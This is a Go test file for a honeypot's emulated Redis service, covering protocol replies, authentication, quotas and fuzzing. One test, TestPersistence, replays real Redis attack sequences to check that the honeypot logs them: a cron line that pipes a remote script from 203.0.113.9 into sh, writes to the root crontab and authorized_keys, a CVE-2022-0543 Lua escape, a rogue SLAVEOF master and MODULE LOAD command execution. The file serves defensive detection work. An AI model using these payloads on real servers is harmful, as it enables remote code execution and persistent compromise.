package redis

import (
	"strconv"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/services/net/wire"
	"github.com/the-it-dept/honeypot/internal/services/net/wire/wiretest"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
)

func TestReplies(t *testing.T) {
	c := wiretest.Dial(t, wiretest.Make(t, New), "redis")
	c.Ask("PING\r\n", "+PONG\r\n")
	c.Ask("*2\r\n$4\r\nECHO\r\n$2\r\nhi\r\n", "$2\r\nhi\r\n")
	c.Ask("SET a \"b c\\n\"\r\nGET a\r\nGET miss\r\n", "+OK\r\n$4\r\nb c\n\r\n$-1\r\n")
	c.Ask("FLUSHALL\r\nDBSIZE\r\nSET k 1 EX 100\r\nTTL k\r\nKEYS *\r\nTYPE k\r\nINCR k\r\n", "+OK\r\n:0\r\n+OK\r\n:100\r\n*1\r\n$1\r\nk\r\n+string\r\n:2\r\n")
	c.Ask("SELECT 99\r\n", "-ERR DB index is out of range\r\n")
	c.Ask("GET\r\n", "-ERR wrong number of arguments for 'get' command\r\n")
	c.Ask("FOO a\r\n", "-ERR unknown command `FOO`, with args beginning with: `a`, \r\n")
	c.Ask("CONFIG GET dir\r\n", "*2\r\n$3\r\ndir\r\n$14\r\n/var/lib/redis\r\n")
	c.Ask("ROLE\r\n", "*3\r\n$6\r\nmaster\r\n:0\r\n*0\r\n")
	c.Ask("EVAL \"return 1\" 0\r\nEVAL \"return redis.call('get',KEYS[1])\" 1 k\r\n", ":1\r\n$1\r\n2\r\n")
	c.Ask("RPUSH l a b c\r\nLRANGE l 0 -2\r\nHSET h f v\r\nHGETALL h\r\nGET h\r\n", ":3\r\n*2\r\n$1\r\na\r\n$1\r\nb\r\n:1\r\n*2\r\n$1\r\nf\r\n$1\r\nv\r\n-WRONGTYPE Operation against a key holding the wrong kind of value\r\n")
	c.Ask("MULTI\r\nGET k\r\nDBSIZE\r\nEXEC\r\n", "+OK\r\n+QUEUED\r\n+QUEUED\r\n*2\r\n$1\r\n2\r\n:3\r\n")
	c.Ask("*1\r\n$99999999999\r\n", "-ERR Protocol error: invalid bulk length\r\n")
	if rest := c.All(); rest != "" {
		t.Errorf("then said %q", rest)
	}
	c.End()
}

func TestInfoAgreesWithTheMachine(t *testing.T) {
	d, _, stop := testkit.Deps()
	defer stop()
	c := wiretest.Dial(t, wiretest.With(t, New, d), "redis")
	c.Send("INFO\r\n")
	i := c.Until("db0:keys=") // the last section
	for _, w := range []string{"\r\n# Server\r\nredis_version:6.0.16\r\n", "os:Linux " + d.Machine.Versions.Kernel + " x86_64\r\n", "# Clients\r\n", "role:master\r\n", "total_system_memory_human:1.9"} {
		if !strings.Contains(i, w) {
			t.Errorf("INFO has no %q", w)
		}
	}
	c.End()
}

// The usual way to get a cron job or a key onto a server through Redis, then CVE-2022-0543.
func TestPersistence(t *testing.T) {
	d, _, stop := testkit.Deps()
	defer stop()
	s := wiretest.With(t, New, d)
	c := wiretest.Dial(t, s, "redis")
	c.Ask("AUTH hunter2\r\nFLUSHALL\r\n", "+OK\r\n+OK\r\n")
	job := "\n\n*/1 * * * * curl -fsSL http://203.0.113.9/x.sh | sh\n\n"
	c.Ask("*3\r\n$3\r\nSET\r\n$1\r\nx\r\n$"+strconv.Itoa(len(job))+"\r\n"+job+"\r\n", "+OK\r\n")
	c.Ask("CONFIG SET rdbcompression no\r\nCONFIG SET dir /var/spool/cron\r\nCONFIG SET dbfilename root\r\nSAVE\r\n", "+OK\r\n+OK\r\n+OK\r\n+OK\r\n")
	c.Ask("CONFIG SET dir /root/.ssh\r\nCONFIG SET dbfilename authorized_keys\r\nBGSAVE\r\n", "+OK\r\n+OK\r\n+Background saving started\r\n")
	c.Ask("CONFIG SET dir /no/such/place\r\n", "-ERR Changing directory: No such file or directory\r\n")
	c.Ask(`EVAL "local io_l = package.loadlib('/usr/lib/x86_64-linux-gnu/liblua5.1.so.0', 'luaopen_io'); local io = io_l(); local f = io.popen('id -un', 'r'); local res = f:read('*a'); f:close(); return res" 0`+"\r\n", "$6\r\nredis\n\r\n")
	c.Ask("SLAVEOF 203.0.113.9 21000\r\nSLAVEOF 203.0.113.9 21000\r\n", "+OK\r\n+OK Already connected to specified master\r\n")
	c.Ask("MODULE LOAD /tmp/exp.so\r\nsystem.exec \"echo pwned\"\r\nSLAVEOF NO ONE\r\n", "+OK\r\n$6\r\npwned\n\r\n+OK\r\n")
	ev := c.End()
	wiretest.Login(t, ev, "default", "hunter2")
	for _, f := range []string{"/var/spool/cron/root", "/root/.ssh/authorized_keys"} {
		e := wiretest.Find(t, ev, "persistence.file", func(e event.Event) bool { return e.File == f })
		if v := e.Data["values"].(map[string]string); v["x"] != job {
			t.Errorf("%s: values %q", f, v)
		}
		b, err := d.Homes.For("127.0.0.1").As(0, 0).ReadFile(f)
		if err != nil || !strings.Contains(string(b), job) {
			t.Errorf("%s: not on the pretend machine: %v", f, err)
		}
	}
	if e := wiretest.Find(t, ev, event.Forward, nil); e.Data["target"] != "203.0.113.9:21000" {
		t.Errorf("forward %+v", e.Data)
	}
	wiretest.Find(t, ev, event.Command, func(e event.Event) bool { return e.Command == "echo pwned" })

	again := wiretest.Dial(t, s, "redis") // the keys are still there for the same source
	again.Ask("DBSIZE\r\nCONFIG GET dbfilename\r\n", ":1\r\n*2\r\n$10\r\ndbfilename\r\n$15\r\nauthorized_keys\r\n")
	again.End()
}

func TestPasswordMode(t *testing.T) {
	c := wiretest.Dial(t, wiretest.Make(t, New, "auth", "password"), "redis")
	c.Ask("INFO\r\n", "-NOAUTH Authentication required.\r\n")
	c.Ask("AUTH admin s3cret\r\nPING\r\n", "+OK\r\n+PONG\r\n")
	wiretest.Login(t, c.End(), "admin", "s3cret")
	d, _, stop := testkit.Deps()
	defer stop()
	d.Options["nosuch"] = "x"
	if _, err := New(d); err == nil {
		t.Error("an unknown option was accepted")
	}
}

func TestDumpChecksum(t *testing.T) {
	if got := crc(0, []byte("123456789")); got != 0xe9c6d914c4b8d9ca { // the test value in Redis's own source
		t.Errorf("crc64 %x", got)
	}
}

func TestJunk(t *testing.T) {
	s := wiretest.Make(t, New)
	wiretest.Junk(t, s, "*1000000000\r\n", "*2\r\n$3\r\nGET\r\n$-5\r\n", "*1\r\n$8388608\r\nshort", "*3\r\n$3\r\nSET\r\n:1\r\n", "SET a 'unfinished\r\n", "POST / HTTP/1.1\r\nHost: x\r\n\r\n", "SCAN 0 COUNT 99999999999999999999\r\nSCAN -1\r\nGETRANGE gateway:model -9999999999 9999999999\r\nEXPIRE gateway:model 9223372036854775807\r\nPEXPIRE gateway:model -9223372036854775808\r\nEVAL x 99\r\nEVAL x -1\r\n")
}

func TestQuota(t *testing.T) {
	c := wiretest.Dial(t, wiretest.Make(t, New), "redis")
	big := strings.Repeat("x", 100_000)
	full := false
	for i := range 30 {
		c.Send("*3\r\n$3\r\nSET\r\n$2\r\nk" + string(rune('A'+i)) + "\r\n$100000\r\n" + big + "\r\n")
		full = strings.HasPrefix(c.Until("\r\n"), "-OOM") || full
	}
	if !full {
		t.Error("a source can store without limit")
	}
	c.End()
}

func FuzzRead(f *testing.F) {
	for _, s := range []string{"*2\r\n$3\r\nGET\r\n$1\r\na\r\n", "PING\r\n", `SET "a\x41\n" 'b\'c'` + "\r\n", "*-1\r\n", "*1\r\n$0\r\n\r\n"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, s string) {
		r := wire.NewReader(strings.NewReader(s))
		defer r.Release()
		for {
			if _, err := read(r); err != nil {
				return
			}
		}
	})
}

func FuzzServe(f *testing.F) {
	for _, s := range []string{"KEYS [a-z\\]*\r\nSCAN 0 MATCH * COUNT 3 TYPE string\r\n", "HELLO 3 AUTH a b SETNAME c\r\nCOMMAND INFO get x\r\n", "EVAL \"return redis.call('set','a',ARGV[1])\" 0 z\r\nSETEX a 10 b\r\n", "MULTI\r\nLPUSH q 1\r\nLPOP q\r\nEXEC\r\n"} {
		f.Add([]byte(s))
	}
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	f.Fuzz(func(t *testing.T, b []byte) {
		if l := strings.ToLower(string(b)); strings.Contains(l, "sleep") {
			return
		}
		s, _ := New(d)
		wiretest.Script(t, s.(svc.Service), b)
	})
}
